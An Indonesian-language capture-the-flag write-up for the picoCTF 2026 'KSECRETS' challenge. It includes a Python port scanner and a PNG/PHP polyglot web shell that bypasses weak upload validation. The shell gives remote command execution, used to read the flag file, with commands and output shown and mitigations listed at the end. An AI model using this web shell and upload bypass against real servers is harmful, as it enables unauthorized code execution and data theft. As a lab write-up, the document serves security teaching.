# picoCTF 2026

## Challenge

KSECRETS

## Kategori

General Skills

## Tingkat Kesulitan

Medium

## Deskripsi

> We have a kubernetes cluster setup and flag is in the secrets. You think you can get it?
>
> Please wait for a minute for the application to be configured!
>
> Kubernetes is running at: xebec.cylabacademy.net : 39341

- **Author:** Darkraicg492
- **Event:** picoCTF 2026

## Analisis

Port `39341` pada host challenge adalah Kubernetes API server (HTTPS) dan menolak akses anonim:

```bash
curl -sk https://xebec.cylabacademy.net:39341/api/v1/namespaces/default/secrets
```

```json
{
  "kind": "Status",
  "apiVersion": "v1",
  "status": "Failure",
  "message": "Unauthorized",
  "reason": "Unauthorized",
  "code": 401
}
```

Karena deskripsi menyebut "wait for a minute for the application to be configured", kemungkinan ada aplikasi web yang di-deploy ke cluster dan diekspos lewat NodePort. Setelah scan port, ditemukan aplikasi web di `http://xebec.cylabacademy.net:29578/`.

Aplikasi tersebut adalah "PNG processing app" (Apache + PHP) dengan fitur upload file. Source code (`index.php`) menunjukkan validasi upload yang lemah:

```php
if (stripos($uploadedFileName, '.png') !== false) {
    $fileContents = file_get_contents($uploadedFile);
    $fileSignature = bin2hex(substr($fileContents, 0, 4));

    if (strpos($fileSignature, '504e47') !== false) {
        $destinationPath = $uploadDirectory . $uploadedFileName;
        move_uploaded_file($uploadedFile, $destinationPath);
        ...
    }
}
```

Masalahnya:
- Nama file hanya dicek mengandung string `.png` (bukan harus berakhiran `.png`).
- "Magic bytes" dicek dengan `strpos` pada 4 byte pertama yang di-hex, bukan validasi struktur PNG sebenarnya.
- File disimpan dengan nama asli ke direktori `uploads/` yang bisa diakses publik.

Akibatnya, file bernama `shell.png.php` dengan isi diawali bytes PNG valid akan lolos validasi, tersimpan di `uploads/`, lalu dieksekusi sebagai PHP oleh Apache.

## Langkah Penyelesaian

1. Verifikasi Kubernetes API memang berjalan tapi membutuhkan autentikasi.

   ```bash
   curl -sk https://xebec.cylabacademy.net:39341/version
   curl -sk https://xebec.cylabacademy.net:39341/api/v1/namespaces/default/secrets
   ```

   Keduanya mengembalikan `401 Unauthorized`.

2. Temukan aplikasi yang di-deploy di cluster dengan scan port.

   ```bash
   # Contoh scan cepat dengan Python (range port)
   python3 - <<'PY'
   import socket, threading, queue
   host = 'xebec.cylabacademy.net'
   q = queue.Queue()
   for p in range(20000, 40000):
       q.put(p)
   def worker():
       while True:
           try: p = q.get_nowait()
           except: return
           try:
               s = socket.create_connection((host, p), 0.3)
               print('OPEN', p)
               s.close()
           except:
               pass
   for _ in range(300):
       threading.Thread(target=worker, daemon=True).start()
   q.join()
   PY
   ```

   Hasil: port `29578` terbuka (NodePort aplikasi web).

3. Buka aplikasi upload dan amati perilakunya.

   ```bash
   curl -sS http://xebec.cylabacademy.net:29578/
   ```

   Halaman menampilkan form upload PNG. Upload PNG valid normal berhasil dan file tersimpan di `/uploads/<nama_file>`.

4. Buat file polyglot PNG + PHP dengan nama double-extension `shell.png.php`.

   ```bash
   # tiny.png adalah PNG valid 1x1
   python3 - <<'PY'
   png = open('tiny.png', 'rb').read()
   payload = png + b"\n<?php system($_GET['cmd'] ?? 'id'); ?>"
   open('shell.png.php', 'wb').write(payload)
   PY

   curl -sS -X POST http://xebec.cylabacademy.net:29578/ \
     -F 'file=@shell.png.php;type=image/png'
   ```

   Respons:

   ```text
   File uploaded successfully and is a valid PNG file. We shall process it and get back to you... Hopefully
   ```

5. Akses file yang diupload untuk mendapatkan RCE.

   ```bash
   curl -sS "http://xebec.cylabacademy.net:29578/uploads/shell.png.php?cmd=id"
   ```

   Output (bagian akhir):

   ```text
   SHELL_OKuid=33(www-data) gid=33(www-data) groups=33(www-data)
   ```

6. Enumerasi filesystem web app.

   ```bash
   curl -sS "http://xebec.cylabacademy.net:29578/uploads/shell.png.php?cmd=ls+-la+/var/www/html/"
   ```

   Output:

   ```text
   -rw-r--r-- 1 root root   49 Sep 23 05:08 GBRDKM3FGA2TQ.txt
   -rw-r--r-- 1 root root 1572 Sep 23 00:59 index.php
   -rw-r--r-- 1 root root  415 Sep 23 00:59 instructions.txt
   -rw-r--r-- 1 root root   62 Sep 23 00:59 robots.txt
   drwxr-xr-x 1 www-data root 84 ... uploads
   ```

7. Baca file yang mencurigakan.

   ```bash
   curl -sS "http://xebec.cylabacademy.net:29578/uploads/shell.png.php?cmd=cat+/var/www/html/GBRDKM3FGA2TQ.txt"
   ```

   Output:

   ```text
   /* academy{c3rt!fi3d_Xp3rt_tr1ckst3r_0b53e058} */
   ```

   (Nama file `GBRDKM3FGA2TQ` juga merupakan Base32 yang decode ke `0b53e058`, sesuai suffix flag.)

## Flag

```text
academy{c3rt!fi3d_Xp3rt_tr1ckst3r_0b53e058}
```

## Kesimpulan

Challenge ini menggabungkan tema Kubernetes dengan kelemahan web app yang di-deploy di cluster. Validasi upload yang hanya mengecek substring `.png` pada nama file dan signature `504e47` pada 4 byte pertama memungkinkan upload polyglot `*.png.php` yang lolos filter tetapi tetap dieksekusi sebagai PHP. Dari RCE tersebut, flag dapat dibaca langsung dari filesystem container. Mitigasinya adalah memvalidasi tipe file secara ketat (bukan sekadar substring), menyimpan upload di luar document root dengan nama acak/tanpa ekstensi executable, dan menonaktifkan eksekusi script di direktori upload.
